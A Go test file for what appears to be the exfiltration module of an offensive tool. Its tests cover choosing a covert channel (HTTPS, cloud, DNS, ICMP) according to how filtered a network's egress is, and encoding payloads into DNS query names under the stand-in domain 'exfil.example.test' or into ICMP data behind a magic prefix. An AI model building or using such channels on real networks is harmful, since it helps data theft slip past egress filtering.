package server

import (
	"bytes"
	"strings"
	"testing"
)

func TestExfilChannelSelectionMatrixFromEgressFacts(t *testing.T) {
	cases := []struct {
		name    string
		facts   ExfilFacts
		want    string
		wantErr bool
	}{
		{"open prefers https", ExfilFacts{Egress: EgressOpen}, ExfilChannelHTTPS, false},
		{"open with cloud staging", ExfilFacts{Egress: EgressOpen, CloudStaging: true}, ExfilChannelCloud, false},
		{"filtered with internal prefers chunked", ExfilFacts{Egress: EgressFiltered, InternalReachable: true}, ExfilChannelChunked, false},
		{"filtered without internal prefers dns", ExfilFacts{Egress: EgressFiltered}, ExfilChannelDNS, false},
		{"filtered forcing icmp", ExfilFacts{Egress: EgressFiltered, Allowed: []string{ExfilChannelICMP}}, ExfilChannelICMP, false},
		{"open forcing icmp", ExfilFacts{Egress: EgressOpen, Allowed: []string{ExfilChannelICMP}}, ExfilChannelICMP, false},
		{"unknown egress is refused", ExfilFacts{Egress: EgressUnknown}, "", true},
		{"unknown channel is refused", ExfilFacts{Egress: EgressOpen, Allowed: []string{"smtp"}}, "", true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, err := SelectExfilChannel(tc.facts)
			if tc.wantErr {
				if err == nil {
					t.Fatalf("SelectExfilChannel(%+v) = %q, want error", tc.facts, got.Channel)
				}
				return
			}
			if err != nil {
				t.Fatalf("SelectExfilChannel(%+v): %v", tc.facts, err)
			}
			if got.Channel != tc.want {
				t.Fatalf("channel = %q, want %q", got.Channel, tc.want)
			}
		})
	}
}

func TestExfilDNSEncoderDeterministicAndBounded(t *testing.T) {
	payload := bytes.Repeat([]byte{0x42}, 120)
	first, err := EncodeExfilDNS(payload, "exfil.example.test")
	if err != nil {
		t.Fatalf("EncodeExfilDNS: %v", err)
	}
	second, err := EncodeExfilDNS(payload, "exfil.example.test")
	if err != nil {
		t.Fatalf("EncodeExfilDNS second: %v", err)
	}
	if strings.Join(first, ",") != strings.Join(second, ",") {
		t.Fatal("DNS encoding is not deterministic")
	}
	if len(first) == 0 || len(first) > exfilDNSMaxRecords {
		t.Fatalf("query count = %d, want 1..%d", len(first), exfilDNSMaxRecords)
	}
	for _, name := range first {
		if len(name) > exfilDNSMaxNameLen {
			t.Fatalf("query name %q exceeds %d bytes", name, exfilDNSMaxNameLen)
		}
		if !strings.HasSuffix(name, ".exfil.example.test") {
			t.Fatalf("query name %q is not under the configured domain", name)
		}
		for _, label := range strings.Split(strings.TrimSuffix(name, ".exfil.example.test"), ".") {
			if len(label) > 63 {
				t.Fatalf("label %q exceeds 63 bytes", label)
			}
		}
	}
	if _, err := EncodeExfilDNS(bytes.Repeat([]byte{0x42}, 4000), "exfil.example.test"); err == nil {
		t.Fatal("oversized DNS payload must be refused")
	}
	if _, err := EncodeExfilDNS(payload, "bad domain"); err == nil {
		t.Fatal("invalid domain must be refused")
	}
}

func TestExfilICMPEncoderDeterministicAndBounded(t *testing.T) {
	payload := bytes.Repeat([]byte{0x17}, 200)
	first, err := EncodeExfilICMP(payload, 7)
	if err != nil {
		t.Fatalf("EncodeExfilICMP: %v", err)
	}
	second, err := EncodeExfilICMP(payload, 7)
	if err != nil {
		t.Fatalf("EncodeExfilICMP second: %v", err)
	}
	if !bytes.Equal(first, second) {
		t.Fatal("ICMP encoding is not deterministic")
	}
	if len(first) != len(exfilICMPMagic)+2+len(payload) {
		t.Fatalf("encoded length = %d", len(first))
	}
	if !bytes.HasPrefix(first, []byte(exfilICMPMagic)) {
		t.Fatal("encoded payload lost the magic prefix")
	}
	if _, err := EncodeExfilICMP(bytes.Repeat([]byte{0x17}, exfilICMPMaxData+1), 1); err == nil {
		t.Fatal("oversized ICMP payload must be refused")
	}
}
